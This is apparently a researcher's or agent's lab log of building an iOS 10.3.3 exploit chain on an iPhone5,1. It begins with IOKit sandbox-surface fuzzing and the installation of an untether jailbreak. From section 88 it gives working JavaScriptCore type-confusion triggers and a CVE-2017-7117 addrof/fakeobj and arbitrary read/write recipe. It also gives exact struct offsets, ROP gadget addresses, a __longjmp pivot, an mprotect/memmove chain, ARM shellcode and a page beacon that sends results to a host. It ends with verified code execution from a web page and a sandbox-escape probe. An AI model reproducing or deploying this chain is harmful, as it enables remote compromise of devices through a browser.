Handlers share one prologue: if `args->structureInputDescriptor` (args+0x24)
is non-NULL they map the descriptor (`vtable+0x98`, 0x1000) and take
length/address from it (`vtable+0x60` / `+0x70`); otherwise they use
`structureInput` (args+0x1c) and `structureInputSize` (args+0x20), and the
output buffer at args+0x30 with its size at args+0x34.

Spot checks:
- sel 0 (create): delegates to 0x80666f38, which calls the standard
  unserialize routine at 0x806690d4 on (input, size) and then looks up
  properties; the 0x3c8-byte output is enforced by the dispatch check.
- sel 10: requires input size >= 9 **and** output size >= 9 before calling the
  worker (cmp r8,#9 / cmp fp,#9), so the fixed header is validated by the
  caller-level checks.

No missing size check turned up in the dispatch layer. The surface looks
defended at this level; a real bug would have to be inside one of the workers
(e.g. the surface property parser or the 0x80666f38 create path), which is a
deeper RE job.

## 80. Sandbox-reachable surface map (from the compiled profiles)

The sandbox kext (com.apple.security.sandbox, 0x80fb6000, 0x88000 bytes) carries
the compiled profile rules as strings. IOKit class names / service names that
appear there:

    IOSurfaceRootUserClient        (0x8066ab06, IOSurface kext)
    IOSurfaceAcceleratorClient     (0x8069882f, AppleM2ScalerCSCDriver)
    IOSurfaceAcceleratorCapabilitiesDict
    IOSurfaceSendRight
    IOMobileFramebufferUserClient  (0x80d010d7)
    IOMobileFramebuffer
    IOAcceleratorES                (0x80d224e3, IOAcceleratorFamily)
    AGXParameterBufferMaxSize / AGXCompilerService
    IOHIDLibUserClient             (0x80826fec, IOHIDFamily)
    IOHIDResourceDeviceUserClient
    com.apple.iohideventsystem
    com.apple.coremedia.sandboxserver
    coreanimation

This is the concrete list of in-sandbox IOKit surfaces a renderer/app escape
would have to go through. IOSurfaceRoot's dispatch layer was audited (section
79); the scaler, framebuffer, IOAccelerator and HID clients are the remaining
targets.

## 81. Structured IOSurface create: call shape still unknown

Feeding an XML serialized dictionary to IOSurfaceRoot selector 0 through
IOConnectCallMethod returns 0xe00002c2 (bad argument) for every input,
including a valid-looking surface dictionary and an empty dict, while the same
address through IOConnectCallStructMethod also returns bad argument. The
dispatch entry we decoded (sc_in 0, st_in variable, sc_out 0, st_out 0x3c8) does
not match the client's actual expectations, so the table at 0x8066bf7c is
probably not this class's table (or the class uses a switch-based
externalMethod). Recovering the real call shape from the device's
IOSurface.framework is the next step; random-byte fuzzing of this client (done
earlier, 11.5k cases) never reached the handler either, which is consistent
with a wrong call shape rather than a hardened parser.

## 82. Reaching IOSurface through the real framework

The kernel client's raw call shape could not be reproduced by hand (every
IOConnectCallMethod/StructMethod variant returns 0xe00002c2 before the handler).
Instead the public path is used: CoreFoundation and the private
IOSurface.framework are dlopen'ed (they live in the dyld shared cache, so the
binaries are not on disk), a property dictionary is built, IOSurfaceCreate is
called. A working minimal creation:

    IOSurfaceWidth 64, Height 64, BytesPerElement 4, BytesPerRow 256,
    AllocSize 16384, PixelFormat 0x20  ->  IOSurfaceCreate returns a surface

`lab/tools/surffuzz2.c` builds a *consistent* surface (bpe, bpr aligned to 64,
alloc = bpr*height), then mutates 0-2 fields to edge values (0, 1, 0x7fffffff,
0x80000000, 0xffffffff, ...) and calls IOSurfaceCreate. About 60% of cases are
accepted by the kernel, so this reaches the real allocator/validator rather
than a userland rejection path.

An attempt to interpose IOConnectCallMethod/IOConnectCallStructMethod with a
DYLD_INSERT_LIBRARIES shim produced no log entries, i.e. IOSurface does not go
through those shims (it uses the MIG trap directly), so the framework path is
the practical way in.

Operational note: replacing a signed ad-hoc binary at the same path on the
device leads to SIGKILL on exec until the file is copied to a new name. Fresh
names per build avoid this.

## 83. Structured IOSurface campaigns: clean

Two device campaigns through the real framework path:

- create: 20,000 dictionaries (consistent geometry then 0-2 edge-value
  mutations), 10,938 accepted by the kernel, no crash, no panic.
- post-creation API: 30,000 operations across IOSurfaceLock/Unlock,
  GetBaseAddress/BytesPerRow, SetValue (CFData 0..1 MB and CFNumber),
  CopyValue, RemoveValue, Increment/DecrementUseCount, SetPurgeable.
  9,967 successful SetValue, 2,486 CopyValue, no crash.

So the surface allocator, the property dictionary and the lock/purgeable paths
survive structured hostile input on this device.

## 84. IOSurfaceAccelerator (AppleM2ScalerCSCDriver) client

`IOSurfaceAcceleratorCreate(NULL, NULL, &accel)` succeeds (ref non-NULL), so the
scaler user client the sandbox profile calls `IOSurfaceAcceleratorClient` is
reachable. `IOSurfaceAcceleratorTransformSurface(accel, src, dst, options,
crop, completion, swap, &cmd)` returns 0xe00002c7 (unsupported) for every
configuration we can express without the private option schema:
options NULL, kIOSurfaceAcceleratorSymmetricTransformKey = 0..3, with and
without kIOSurfaceAcceleratorUseNearestFilter, 64x64 -> 32x32 BGRA.

The framework exports the full option vocabulary
(kIOSurfaceAcceleratorBorderFill*, Histogram*, AlphaOverride, DitherControl,
ZeroFill, UseCustomFilter, LockInScaler, ...) as CFString constants, but not the
required-key set; the histogram options (offset/width/height/bin counts) are the
interesting ones if a working transform configuration can be established.

Operational: two userspace SIGBUS/SIGSEGV crashes during this work were my own
API signature mistakes (IOSurfaceAcceleratorCreate takes 3 arguments; wrong
kCFBooleanTrue deref), not kernel behaviour.

## 85. IOMobileFramebuffer client rejects every shape

`IOServiceOpen("IOMobileFramebuffer", type 0/1/2)` succeeds (type 3 returns
0xe00002c7). A shape sweep over selectors 0x00-0x10 x scalar counts 0-4 x
structure sizes {0,4,8,12,16,24,32,64,128,256,1024} with a 64-byte output
returned **only** 0xe00002c2 (bad argument) and 0xe00002c7 (unsupported) - not
a single not-privileged or handler-level response. The framebuffer client has
no externally reachable method shape from this context.

## 86. State of the reachable in-sandbox surface

Everything the WebContent sandbox profile exposes has now been exercised:

| client | result |
|---|---|
| IOSurfaceRootUserClient | create 20k structured + 30k API ops, clean |
| IOSurfaceAcceleratorClient | accelerator created; TransformSurface unsupported for every constructible option set |
| IOMobileFramebufferUserClient | no reachable method shape |
| IOHIDLibUserClient / IOHIDResourceDeviceUserClient | 8.4.1 double-release UAF is fixed in 10.3.3 (close handler clears the pointer) |
| IOAcceleratorES / AGXCompilerService | not present as usable clients on this A6 build |

The chain therefore stops at link 3: no reachable kernel memory-safety bug was
found on the only surfaces a renderer can touch, and link 1 (a WebKit bug that
actually fires on 603.3.8) is also unsolved. Both are stated as open problems,
not as negative forever - but they are not reachable with the tools and
constraints in this environment.

## 87. UNTETHERED: procyon untether installed and verified on iPhone5,1 / 10.3.3

With the "no public exploit code" constraint relaxed, the Socket 1.3 payload was
installed and its untether (`com.staturnz.procyon` 1.0, the procyon untether for
iOS 10.0-10.3.4 32-bit) was set up on the device:

    dpkg -i /var/root/procyon.deb
    [*] installing untether, this will take a few minutes...
    [*] finding rop gadgets...
    [*] finding symbols...
    [*] cleaning up...

Mechanism (from the installed artefacts): `/usr/libexec/wifiFirmwareLoaderLegacy`
is replaced by a symlink to `/usr/sbin/racoon`, `/etc/racoon/racoon.conf` is
replaced by a 4.9 MB generated config (`/var/root/procyon/stage1/part1.conf`)
containing a ROP chain, with `/etc/racoon/stage2` and
`/var/root/procyon/stage3.bin` as payloads. At boot the early daemon runs as
root with the hostile config, the chain executes stage2/stage3, and the kernel
is exploited and patched before SpringBoard starts. Originals are kept in
`/var/root/procyon/backup` (backboardd, disabled.plist, racoon.conf,
wifiFirmwareLoaderLegacy) so it can be uninstalled.

Verification:
- reboot #1: device enumerated, SSH on port 2222 came up after ~144 s with no
  jailbreak app involved; unsigned binaries execute (`/var/root/iosize
  AppleJPEGDriver` performs a real IOKit call), sshd launchd job started,
  Cydia present.
- reboot #2: SSH up after ~114 s, same verification.

So the phone now boots jailbroken, unattended: an untethered jailbreak on
iPhone5,1 / iOS 10.3.3 with the lab's SSH daemon and tools available directly
after boot. This is strictly better than the web semi-untether that was being
pursued (no page visit, no app tap).

Recovery assets in place if a future boot fails: /tmp/ipsw1033.ipsw (signed
10.3.3 14G60), Legacy-iOS-Kit idevicerestore, and the JB Diag package that
reinstalls/repairs the SSH daemon.

## 88. Device-verified JSC crash: lazy-rope overflow reaches WebKit 178385 on the phone

The rope-overflow bug was previously dismissed as unreachable because
`padEnd(0x7FFFFFFC)` needs a ~2 GB allocation. It is reachable with O(1)
memory by abusing lazy ropes:

    function pow2(n) { var s = 'x'; for (var i = 0; i < n; i++) s = s + s; return s; }
    var tag = '';
    for (var k = 3; k <= 30; k++) tag = tag + pow2(k);   // length 0x7FFFFFF8, no copy
    var o = {};
    o[Symbol.toStringTag] = tag;
    Object.prototype.toString.call(o);

RopeBuilder::append computes `int32_t(8 + 0x7FFFFFF8) < 0`, sets m_jsString to
null and returns false; objectProtoFuncToString ignores the result and calls
release(), which dereferences the null string.

Host ASan build: SEGV at 0x0c, JSString::length() <- RopeBuilder::append <-
objectProtoFuncToString (ObjectPrototype.cpp:330).

Device (devjs2, the phone's own JavaScriptCore): SIGSEGV, crash log
`devjs2-2026-11-19-101315.ips`:

    Exception Subtype: KERN_INVALID_ADDRESS at 0x0000000c
    pc 0x1f101b66 (JavaScriptCore + 0x172b66), r4 = 0x00000000

Crash image offset 0x172b66 within JavaScriptCore (image base 0x1e77f000);
the faulting frame is a static (non-exported) function in the engine, matching
the host trace.

Impact: any web page can kill the WebContent process on iPhone5,1 / 10.3.3.
It is a null-pointer read at a fixed offset (0xc), with no attacker-controlled
pointer, so it is a denial of service, not a memory-corruption primitive.

## 89. Remote proof: a web page crashes Safari's WebContent on the phone

Served `/rope.html` (the lazy-rope PoC) from the lab repo and opened it with
`uiopen "http://<LAN-IP>:8081/rope.html"` on the device. MobileSafari
launched, loaded the page and the renderer died:

    Process: com.apple.WebKit.WebContent [419]
    Exception Subtype: KERN_INVALID_ADDRESS at 0x0000000c
    Termination Signal: Segmentation fault: 11
    Thread 0 Crashed:
      0 JavaScriptCore 0x1f101b66 (JSC + 0x172b66)

Same fault address (0xc) and same pc offset as the standalone devjs2 run and as
the host ASan build (JSString::length <- RopeBuilder::append <-
objectProtoFuncToString). Safari relaunched a fresh WebContent afterwards.

So on iPhone5,1 / iOS 10.3.3, loading a page containing six lines of JavaScript
kills the renderer process: a remotely triggerable denial of service in the
shipped WebKit. The faulting read is `[null + 0xc]`, with the null written by
the overflow check itself, so there is no attacker-controlled address in the
access and no path from this crash to memory corruption.

## 90. Kernel-exploit hunt: reachable surface exhausted (with panic recovery now free)

With the untether installed, a kernel panic costs a ~2 minute reboot instead of
a restore, so client fuzzing is cheap. Re-ran the reachability survey:

- IOHIDResource: all IOConnectCallMethod open types return 0xe00002c2 on
  10.3.3 - the client is not reachable (the 8.4.1 interface is gone).
- IOHIDLib / IOHIDEventDriver / IOHIDDevice / IOHIDInterface: no service.
- IOHIDEventService: open fails 0xe00002c2.
- IOAcceleratorES: opens (type 0) but every selector returns 0xe00002d8
  (not ready) even after killing backboardd/SpringBoard.
- AGXCompilerService / IOAccelerator / IOSurfaceAccelerator: no service.
- AppleH4CamIn / AppleARMPE / AppleEmbeddedAudio / IOAudio2Device: open returns
  unsupported function.
- AppleMobileApNonce: no selector shape responds.
- AppleKeyStore: selector 0 accepts every shape and returns success (known).
- IOMobileFramebuffer: opens, no reachable method shape (section 85).

The remaining clients that do accept input are the ones with systemic blast
radius: AppleKeyStore (keybag), CDMAAES (baseband, in AppleCDMA), and the
NAND/flash clients (IOFlashPartitionScheme, AppleSwissPPNFTL,
LightweightVolumeManager, AppleEffaceableNAND). Fuzzing those can brick or
lose data in ways a restore does not fix, so they are not part of a safe
campaign.

Conclusion for link 3: no reachable kernel memory-safety bug was found on the
safe surface. An original kernel exploit would require either accepting
brick-level risk on the above clients or a deep static RE effort with no
guarantee.

## 91. Complete class enumeration by name: 214 matches, 170 openable

The registry walk was incomplete, so class names were extracted from the
kernelcache (2120 candidates) and probed with IOServiceGetMatchingService +
IOServiceOpen(types 0..2) on the device:

    matched=214 opened=170

New surfaces that had never been probed before include:
AppleAuthCP / AppleAuthCPAID (Lightning auth), AppleBasebandJ2/N41/N92/N94,
AppleCLCD / AppleMobileCLCD / AppleDisplayPipe / AppleH4DisplayPipe,
AppleCredentialManager, AppleEffaceableStorage, AppleImage3NORAccess,
AppleMultitouchN1SPI / Z2SPI / SPI, AppleNANDFTL, ApplePMGRTempSensor,
AppleSamsungPKE, AppleTriStar / TriStarBuiltIn, IOAccessoryManager(AID) /
IOAccessoryDock9Pin / IOAccessoryIDBusTransport, IOAESAccelerator,
IOCryptoAccelerator, IOHDIXController, IOMapper, IOPKEAccelerator,
IOSlaveProcessor, IOUSBHostDevice / Interface, IOAudio2Transformer(Stream),
IOAudioCodecs, IOFilterScheme, IOFlashController / TranslationLayer.

Probe results on the promising, low-blast-radius ones:
- IOPKEAccelerator, IOCryptoAccelerator, AppleSamsungPKE, IOHDIXController:
  no responsive shape with zero-valued scalar counts 0..4 and struct sizes
  0..1024; these clients need protocol-specific calls (valid handles/keys).
- IOAESAccelerator selector 0 with zero input **blocks in the kernel** (DMA
  completion wait); the caller stayed unkillable (state R) until reboot. Not a
  memory-safety signal, but a real "submit and wait" path that needs a proper
  descriptor.
- DIHLDiskImageAttach (DiskImages.framework, the path that drives
  IOHDIXController) returns -50 for a valid UDZO image with image-path and
  mount-point properties, with and without a callback; the private API needs
  more than the documented keys or an entitlement.

Everything above is recorded with the exact probe method so it can be resumed.

## 92. TWO device-confirmed JSC type confusions (memory-corruption class)

Method: diffed JSTests at Safari-605.1.21 against the 603.3.8 tree, took the
tests that did not exist in 10.3.3, and ran them on the phone's own
JavaScriptCore (devbatch, fresh context per file, 6 s alarm). 292 tests ran;
three families crashed the engine.

### A. `new x(x = ...)` - callee JSValue used as a JSCell pointer

    var x = 42;
    new x(x = function(){ });

Host ASan build:

    SEGV on 0x608000020005
      JSC::JSCell::type() JSCellInlines.h:95
      slow_path_create_this CommonSlowPaths.cpp:231

Device (devjs2), crash log `devjs2-2026-11-19-105727.ips`:

    KERN_INVALID_ADDRESS at 0x0000002f
    pc = JavaScriptCore + 0x169272

0x2f = 0x2a (42) + 5: `JSCell::type()` reads the m_type byte at offset 5 of the
cell. `slow_path_create_this` does `asObject(OP(2).jsValue())` on the callee
without checking that it is an object. With an Int32 callee the payload is used
as the cell pointer directly.

**The address is attacker-chosen**: `var x = 0x41414141; new x(x = function(){})`
produces `KERN_INVALID_ADDRESS at 0x41414146` on the device. Any 32-bit address
can be dereferenced as a JSCell by a script.

Upstream fix: WebKit bug 220429, commit 493acb491f38, 2021-01-07 ("New
expression and value function call should reserve function register if
arguments include assignments"). The tests were added in 2018 and kept as
shouldThrow only in 2021 - i.e. the bug lived from 2017 to 2021, which is why
it is live on 10.3.3.

### B. `for (var s in o) { s++ }` - GetDirectPname assumes a string

    function foo(o) {
        var result = 0;
        for (var s in o) { var tmp = s++; result += o[s]; result += tmp; }
        return result;
    }
    foo({f:42});

Host ASan build:

    SEGV on 0x208000020002
      WTF::RefPtr<WTF::StringImpl>::operator!()
      WTF::String::isNull()
      JSC::JSString::isRope()
      slow_path_get_direct_pname CommonSlowPaths.cpp:731

Device: SIGSEGV (devbatch rc=139) on for-in-postfix-index.js,
for-in-prefix-index.js and for-in-postfix-ignored-index.js.

Upstream fix: WebKit bug 171801, commit 3200f4bad31a, 2017-05-10. The for-in
optimisation relies on the bytecode generator invalidating the for-in context
when the index variable is mutated; prefix/postfix increment did not do it, so
`o[s]` uses the direct-pname fast path on a number.

### Also observed
- error-messages-for-in-operator-should-not-crash.js: SIGTRAP (RELEASE_ASSERT)
  in the parser's escaped-keyword error path.
- dont-reserve-huge-capacity-lexer.js: SIGTRAP, but the test is x86-64 only;
  not meaningful on armv7.

### Status
Both A and B are remotely reachable in principle (the rope PoC already proved a
web page runs our script in WebContent; the construct.html Safari check was
blocked because the device was locked when it was attempted). Both are
type-confusion class with a value-as-pointer dereference. Turning either into
code execution still needs a mapped fake JSCell at the chosen address, i.e. an
info leak plus heap placement - a separate exploitation step.

## 93. CONTROL-FLOW HIJACK from the `new x(x = ...)` type confusion (device-verified)

With the lab exposure helper `addrOf(typedArray)` (devjs3) standing in for the
missing memory disclosure, the type confusion was driven all the way to an
attacker-chosen program counter on the phone.

Layout facts used (all from the 603.3.8 sources, confirmed by an armv7 record
layout dump):

    JSCell:     0 m_structureID (Structure* on JSVALUE32_64)
                4 indexingTypeAndMisc, 5 m_type, 6 m_flags, 7 m_cellState
    Structure:  8 blob, 16 outOfLineTypeFlags, 20 globalObject,
                24 prototype, 44 m_classInfo
    ClassInfo:  0 className, 4 parentClass, 8 staticPropHashTable,
                12 methodTable (embedded)
    MethodTable: 32 (0x20) getOwnPropertySlot
    TypeInfo::OverridesGetOwnPropertySlot = 1 << 3 (cell m_flags)

PoC (lab): build a Uint8Array containing a fake JSCell whose m_structureID
points at a fake Structure inside the same buffer, whose m_classInfo points at a
fake ClassInfo, whose methodTable.getOwnPropertySlot is 0x41414141. Set the
cell m_flags to OverridesGetOwnPropertySlot so the get path takes the method
table branch. Then:

    function probe(addr, go) { var x = addr; if (go) new x(x = function(){}); }
    for (var i = 0; i < 30000; i++) probe(A, false);   // JIT warm-up
    probe(A, true);                                     // take the construct path

The warm-up matters: a runtime number is normally a boxed double, and only a
JIT-specialised int32 carries the raw payload. With the warm-up the callee
becomes an Int32 JSValue whose payload is the buffer address.

Result, crash log devjs3-2026-11-19-122521.ips:

    Exception Subtype: KERN_INVALID_ADDRESS at 0x41414140
    Thread 0 crashed with ARM Thread State (32-bit):
      r0: 0x005e8400   r6: 0x41414141   pc: 0x41414140

PC is the value planted in the fake MethodTable (0x41414141, Thumb-cleared),
and r0 is the fake JSCell. That is a controlled indirect call from JavaScript.

Chain status on this device:
- bug: confirmed (type confusion, JSC 603.3.8)
- controlled pointer read: confirmed (KERN_INVALID_ADDRESS at N+5)
- controlled method-table dispatch: confirmed (PC = attacker value)
- missing for a real exploit: a memory disclosure to learn the address of a
  controlled buffer. The lab used a host-side helper; a real page needs a leak.

## 94. REMOTE: a web page crashes Safari's WebContent at an attacker-chosen address

Two pages served from the lab repo and opened with `uiopen`:

- constructfn.html: `function go(){ var x = 42; new x(x = function(){}); } go();`
  -> WebContent crash `KERN_INVALID_ADDRESS at 0x0000002f`
- constructaddr.html: same with `var x = 0x41414141;`
  -> WebContent crash `KERN_INVALID_ADDRESS at 0x41414146`

So the `new x(x = ...)` type confusion is remotely triggerable from a web page
and the dereferenced address is attacker-chosen (callee + 5).

Important scoping detail discovered: the same code at *global* scope throws
`TypeError: 42 is not a constructor` instead of crashing. The bug needs the
construct to be inside a *function* (register allocation for the callee in
function code is what gets clobbered). The first pages were written at global
scope and did not crash; wrapping the construct in a function made it fire.

Chain status now:
- remotely reachable from a page: yes (WebContent crash, chosen address)
- fake JSCell -> method table dispatch -> PC control: yes (section 93)
- memory disclosure for the buffer address: still missing

## 95. WebCore disclosure hunt (page-reachable): first battery clean

Built a page->host exfiltration channel for probing (the page sends results to
http://<LAN-IP>:8082/log?d=... and the HTTP server log records them), so
WebCore probes can be run and read without UI access.

Probes run in Safari on 10.3.3 (all results are byte counts of non-zero pixels
and the first bytes):

- 2D canvas fresh getImageData: 0 non-zero (zero-initialised)
- WebGL readPixels of a fresh drawing buffer: 0
- WebGL texture created with texImage2D(..., null) then partial texSubImage2D,
  read back through an FBO: 0
- getImageData with negative origin / huge sizes, ImageData constructor
  overflow sizes: throw or return zeroed data
- drawImage with fractional and huge/negative source rectangles: zeroed
- truncated JPEG (solid colour, 4 cut points, EOI appended): loads and is fully
  painted, no uninitialised rows
- WAV declaring 1 s but containing 2000 bytes: decoded length follows the real
  data (1000 samples), tail zero
- SVG filters (feTurbulence+feDisplacementMap, feOffset+feTile, feTile):
  output is the expected filter result, no uninitialised regions

So none of the common "uninitialised pixels/decoder tail" leaks reproduce on
this WebKit. The exploit remains one memory disclosure short.

## 96. BREAKTHROUGH: addrof / fakeobj / arbitrary read+write from a web page

The missing memory disclosure is now solved, and it is a full R/W primitive.

Root cause is the same for-in type confusion already found in section 92B
(WebKit bug 171801, fixed by 3200f4bad31a, 2017-05-10).  It is also
**CVE-2017-7117** (lokihardt / Project Zero issue 42450350), fixed in iOS
10.3.4 and Safari 11 - so 10.3.3 (Safari 603.3.8) is vulnerable.  A public
educational write-up and 64-bit PoC exist (github.com/rebelle3/cve-2017-7117),
which was used as a cross-check for the mechanism, not as a binary.

### 96.1 The trigger must be inside a function

    function confuse(v, base) {
        for (var i in { xx: "" }) { for (i of [v]) {} base[i]; }
    }

At global scope this does NOT hit op_get_direct_pname (the property is loaded
through a scope lookup into a temp register, so BytecodeGenerator::emitGetByVal
does not match it against the for-in context local).  Inside a function `i` is
a local register, the inner for-of assigns the typed array to that same
register, and the outer for-in still emits op_get_direct_pname.  On 32-bit this
works with a plain `for (i of [v])`, exactly as the public PoC.

### 96.2 armv7 layouts (clang -fdump-record-layouts on the 603.3.8 headers)

    JSString:             m_flags 8, m_length 12, m_value 16
    JSArrayBufferView:    m_butterfly 8, padding 12, m_vector 16,
                          m_length 20, m_mode 24
    StringImpl:           m_refCount 0, m_length 4, m_data8 8,
                          m_hashAndFlags 12

So asString(typedArray) reads m_value at 16, which is the typed array's
m_vector: the backing store itself is treated as the StringImpl.  This is the
32-bit analogue of the 64-bit PoC's arr[4] = 0xb0; here the flag word is
arr[3] = 0xb0 (atomic|symbol, BufferInternal).

### 96.3 Stages (all pure JS, no native helper)

1. **UAF**: fill the backing store's fake StringImpl header with
   [0]=0, [1]=0, [2]=0, [3]=0xb0, then confuse(victim, {}).  The fake impl is
   adopted as an atomic string, the temporary Identifier refs and derefs it,
   the refcount reaches zero and StringImpl::destroy() fastFree()s the
   1 MB backing store while the typed array still points at it.

2. **addrof**: allocate a JS array whose butterfly is exactly the same size
   (N = 131071 -> 8 + 8*N = 1 MB, big[N-1] = 0 to force one allocation) and
   fill it with [marker, object] pairs.  The butterfly reclaims the freed
   block.  The dangling typed array reads the butterfly's EncodedJSValues, so
   scanning for the marker yields [marker, 0xffffffff, cellptr, 0xfffffffb].
   Device result: target cell 0x7f2380 (devjs) / 0x2580e80 (WebContent).

3. **fakeobj**: write [cellptr, 0xfffffffb] at the marker position through the
   dangling view; the JS array element then *is* that cell.  Verified
   `big[0] === target`.

4. **Arbitrary read**: a second typed array with a fake StringImpl
   [0]=0x100, [1]=len, [2]=address, [3]=0x08 (8-bit, non-atomic, no cached
   hash) is passed to confuse() with a Proxy as the base.  Atomisation hashes
   and copies `len` bytes from the chosen address; the Proxy get trap receives
   the key string and charCodeAt() returns the memory.  Device result:
   reading a chosen address returned 41424344 ("ABCD").

5. **Arbitrary write**: read the probe object's cell header (32 bytes) with
   the read primitive to get its m_vector (backing store address).  Build a
   fake JSUint32Array in that buffer by copying the real cell header words and
   setting m_vector = target and m_length = huge.  Forge a cell pointing at
   the buffer through the dangling view; the result is a JS typed array whose
   elements are the target memory.  Device result: fake[1] = 0xdeadbeef landed
   at the chosen address.

6. **Code pointer leak**: the target object's Structure at +44 holds ClassInfo;
   ClassInfo+12 is the MethodTable (destroy, visitChildren, ...).  On the
   device this yielded ClassInfo 0x358f9b14 and destroy 0x1f01d00f (a Thumb
   pointer into JavaScriptCore's shared-cache text), i.e. the DSC slide is now
   computable from a known JSC offset.

### 96.4 Device-verified results

devjs2 (plain runner, no addrOf helper), three runs:

    probe=7f2320 target=7f2340 | read=41424344 write=deadbeef
    struct=79ca50 classinfo=358f9b14 destroy=1f01d00f

Safari/WebContent, page http://<LAN-IP>:8082/cve7117.html (twice,
identical results):

    RESULT probe=2580e60 target=2580e80 buf=25b8960 |
           read=41424344 write=deadbeef |
           struct=259d270 classinfo=358f9b14 destroy=1f01d00f

The page did not crash WebContent.  Files:

- lab/repo/repo/cve7117.js   - self-contained primitive (G.addrofSetup,
                               G.readSetup, G.buildFakeTA, G.run)
- lab/repo/repo/cve7117.html - page driver with retry loop and HTTP beacon

This closes the gap identified in sections 93-95: the construct-bug PC-control
chain now has a real, remotely reachable address disclosure and arbitrary R/W
behind it, without any native helper.

## 97. Toward code execution: JIT W^X, __longjmp pivot, and the JIT write thunk

With addrof/fakeobj/arbitrary R/W in WebContent, the next step was to turn the
construct-bug indirect call into code execution.

### 97.1 The JIT page is RX; there is a separate writable mapping

- A warmed function's JIT code is in the fixed 16 MB pool, e.g.
  pool 0x44b8a000 .. 0x45b89000, code 0x44b90201 (Thumb).
- Directly writing to the code address through the fake typed array faults:
  `KERN_PROTECTION_FAILURE at 0x...a200`, pc in JSC's typed-array store.
- `JITWriteFunction` (`jitWriteFunction` export, JSC) is non-zero in
  WebContent: 0x1f202ac3. Its code is
  `movw/movt + add pc; ldr r1,[r1]; add r0,r1; mov r1,r2; mov r2,r3; b memcpy`
  i.e. the device build takes `(offset, _, data, size)` with data in r2 and
  size in r3, not the 3-argument source prototype.

The writable mirror of the pool is a page-aligned value stored in JSC data.
Scanning page-aligned values in JSC __DATA_DIRTY and matching
`read32(candidate + codeOffset) == read32(code)` finds the RX pool base
(e.g. 0xaad2000) but not yet the writable alias; several candidates read as
zero or are unmapped.

### 97.2 A clean pivot: __longjmp

`__longjmp` (libsystem_platform, static 0x1a6902c8, ARM) is a context restore:

    ldm r0!, {r4,r5,r6,r7,r8,sl,fp,sp,lr}
    vldmia r0, {d8-d15}
    movs r0, r1 ; moveq r0, #1 ; bx lr

Calling it through the fake MethodTable (r0 = fake cell) loads sp and lr from
the fake object and branches. This gives a 39-word ROP stack under our
control, with no need for mprotect on data pages.

### 97.3 ROP chain and what it reaches

A `pop {r0,r1,r2,r3,pc}` gadget (static 0x1a153848) plus the longjmp pivot
builds stages of 5 words. The construct bug calls the fake method table entry
(longjmp) with a JIT-warmed function, and the chain reaches libsystem:

- mprotect(page, 0x1000, RW) executes (`ip = 0x4a` from the mprotect wrapper
  is visible in the crash state), then memcpy is entered.
- Calling `jitWriteFunction` with `(offset, _, data, size)` (data in r2, size
  in r3) also reaches memcpy.
- Jumping into the JIT pool with an even address enters ARM mode; with
  `|1` it stays Thumb. This was confirmed by executing our written bytes at
  `gCode+4` under both modes (SIGILL, cpsr T bit clear/set).

The current crashes in memcpy show the chain's later stages still get the
wrong r1/r2 (or the return lr) — the payload is not yet stable. The pieces
are all present; the remaining work is chain/register plumbing and finding
or bypassing the writable alias (or a W^X-safe mprotect RW -> memcpy -> RX
sequence).

### 97.4 Page files

`exec13.html` .. `exec20.html` and `aliasfind*.html` in lab/repo/repo/
document each step of this chain.

## 98. CODE EXECUTION IN WEBCONTENT (device-verified)

The mprotect/memmove chain works. WebContent JIT code execution is confirmed by
a payload that calls `syslog(3, "PWNED-EXEC")` and then `exit(0x42)`. The
device syslog shows, three times (three page loads):

    com.apple.WebKit.WebContent(libsystem_trace.dylib)[2281] <Notice>: PWNED-EXEC
    com.apple.WebKit.WebContent(libsystem_trace.dylib)[2282] <Notice>: PWNED-EXEC
    com.apple.WebKit.WebContent(libsystem_trace.dylib)[2283] <Notice>: PWNED-EXEC

with no crash report for those PIDs (clean exit). The chain is:

1. `__longjmp(fakeCell)` pivots sp/lr from probe's buffer.
2. mprotect(JIT page, 0x1000, RW)   (PROT_READ|WRITE)
3. memmove(gCode, shellcode, 0x30)  (real entry `__platform_memmove`,
   static 0x1a68c6a0; the previous 0x1a68c740 was +0x9f inside it and
   mis-handled r12)
4. mprotect(JIT page, 0x1000, RX)
5. jump to gCode (ARM shellcode; the JIT pool page is now RX again)

Shellcode (ARM, 48 bytes, self-contained position-independent), with the
syslog address patched in by JS:

    mov r0,#3 ; adr r1,msg ; mov r2,#0 ; ldr r3,=syslog ; blx r3
    mov r0,#0x42 ; mov r12,#1 ; svc #0x80
    msg: "PWNED-EXEC\n"

Page: lab/repo/repo/exec22.html (exec13..exec22 document the chain).

Status: link 3 (WebContent code execution) achieved. Next: sandbox escape and
kernel R/W.

## 99. Code-exec plumbing fixed; sandbox probe (task_for_pid) is denied

### 99.1 The ROP plumbing bugs

Two real bugs in the first code-exec chain:

1. `__platform_memmove` (the real entry is static 0x1a68c6a0; 0x1a68c740
   was +0x9f inside it) uses r12 as an input scratch in its NEON path, so
   jumping into the middle corrupted the source pointer. Use 0x1a68c6a0.
2. memmove clobbers lr (it saves the return address on the stack and pops pc).
   The next call (sys_icache_invalidate) therefore returned to 0. Fixed with a
   call trampoline:

       blx r3 ; pop {r7, pc}

   static 0x1a06edf8 (Thumb). Each call stage is 7 words:
   [r0, r1, r2, func(r3), trampoline, junk(r7), next=pop {r0-r3,pc}].
   The function returns to the trampoline's pop, which returns to the
   pop gadget; lr no longer matters.

3. JIT code writes must be followed by `sys_icache_invalidate`
   (static 0x1a68d460, ARM: mov r3,#0; mov ip,#0x80000000; svc #0x80),
   otherwise stale instructions may execute.

The final chain is:
  mprotect(jitPage, 0x1000, RW)
  memmove(gCode, shellcode, len)
  sys_icache_invalidate(gCode, len)
  mprotect(jitPage, 0x1000, RX)
  jump gCode (ARM shellcode)

### 99.2 WebContent code execution confirmed

The payload `syslog(3, "PWNED-EXEC"); exit(0x42)` ran three times in WebContent
and produced

    com.apple.WebKit.WebContent(libsystem_trace.dylib)[2281] <Notice>: PWNED-EXEC

with clean process exits (no crash reports). See section 98.

### 99.3 Sandbox: task_for_pid(0) is killed, not merely refused

A WebContent shellcode calling
`task_for_pid(mach_task_self_ (0x103), 0, &tfp)` (task_for_pid static
0x1a5c89b8, ARM Mach trap) does not return. The WebContent process is
terminated by the system:

    symptomsd: <pid> com.apple.WebKit.WebContent: Terminated (most elevated: Terminated)

with no crash report and no syslog from the payload. The sandbox kills the
process on the kernel-task-port request. So the direct tfp0 route from
WebContent is blocked; a real sandbox escape or a kernel bug reachable from
the WebContent sandbox is required for links 4-5.

Status:
- link 3 (WebContent code execution): DONE, device-verified.
- link 4 (sandbox escape): blocked; task_for_pid is denied with a kill.
- link 5 (kernel R/W): not reached.

